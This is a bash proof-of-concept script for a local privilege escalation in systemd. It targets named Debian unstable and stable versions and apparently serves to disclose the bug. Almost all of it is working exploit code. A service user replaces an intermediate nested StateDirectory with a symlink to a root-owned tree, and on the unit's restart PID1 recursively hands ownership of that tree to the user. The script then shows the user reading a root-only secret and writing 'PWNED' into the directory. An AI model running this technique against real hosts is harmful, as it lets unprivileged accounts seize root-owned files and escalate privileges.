#!/bin/bash
# systemd LPE proof (local unprivileged service user -> root-owned tree chowned to user).
# Target: systemd 263~rc3-1 (Debian unstable) / 262.2 stable. Fix ac927fce28 is on main only.
# Run as root inside a systemd-booted test host/container.
# Scenario: a system unit runs as testuser and uses nested StateDirectory entries.
set -u
canary=/var/tmp/canary-sd-lpe
rm -rf "$canary" /var/lib/execdir-nested-mid
mkdir -p "$canary/target/db"
echo "TOP-SECRET-ROOT-ONLY" > "$canary/target/db/secret"
printf '#!/bin/sh\necho root-script\n' > "$canary/target/db/root-helper.sh"
chmod 0700 "$canary/target/db"
chmod 0600 "$canary/target/db/secret"
chmod 0700 "$canary/target/db/root-helper.sh"
echo "== [1] before: root-owned secret, NOT readable by testuser =="
ls -ld "$canary/target" "$canary/target/db"
stat -c 'db: %U:%G %a' "$canary/target/db"
stat -c 'secret: %U:%G %a' "$canary/target/db/secret"
runuser -u testuser -- cat "$canary/target/db/secret" 2>&1 | sed 's/^/   testuser: /'

echo "== [2] first unit start: creates /var/lib/execdir-nested-mid and .../data/db owned by testuser =="
systemd-run --wait -p User=testuser -p Group=testuser \
  -p "StateDirectory=execdir-nested-mid execdir-nested-mid/data/db" /bin/true

echo "== [3] service user swaps the INTERMEDIATE 'data' directory for a symlink to the root-owned target =="
runuser -u testuser -- bash -c \
  'mv /var/lib/execdir-nested-mid/data /var/lib/execdir-nested-mid/data.old && ln -s /var/tmp/canary-sd-lpe/target /var/lib/execdir-nested-mid/data'
ls -la /var/lib/execdir-nested-mid/

echo "== [4] unit starts again (restart): vulnerable PID1 follows the intermediate symlink =="
systemd-run --wait --unit=test-execdir-lpe.service -p User=testuser -p Group=testuser \
  -p "StateDirectory=execdir-nested-mid execdir-nested-mid/data/db" /bin/true
echo "   unit result: $(systemctl show -P ExecMainStatus test-execdir-lpe.service) (0=success; fixed systemd would be 238/STATE_DIRECTORY)"

echo "== [5] after: root-owned tree was recursively chowned to testuser by PID1 =="
stat -c 'db: %U:%G %a' "$canary/target/db"
stat -c 'secret: %U:%G %a' "$canary/target/db/secret"
echo "   testuser reading previously root-only secret:"
runuser -u testuser -- cat "$canary/target/db/secret" 2>&1 | sed 's/^/   testuser: /'
echo "   testuser writing into the previously root-only directory:"
runuser -u testuser -- bash -c 'echo PWNED > /var/tmp/canary-sd-lpe/target/db/pwned' 2>&1 | sed 's/^/   testuser: /'
ls -la "$canary/target/db/"
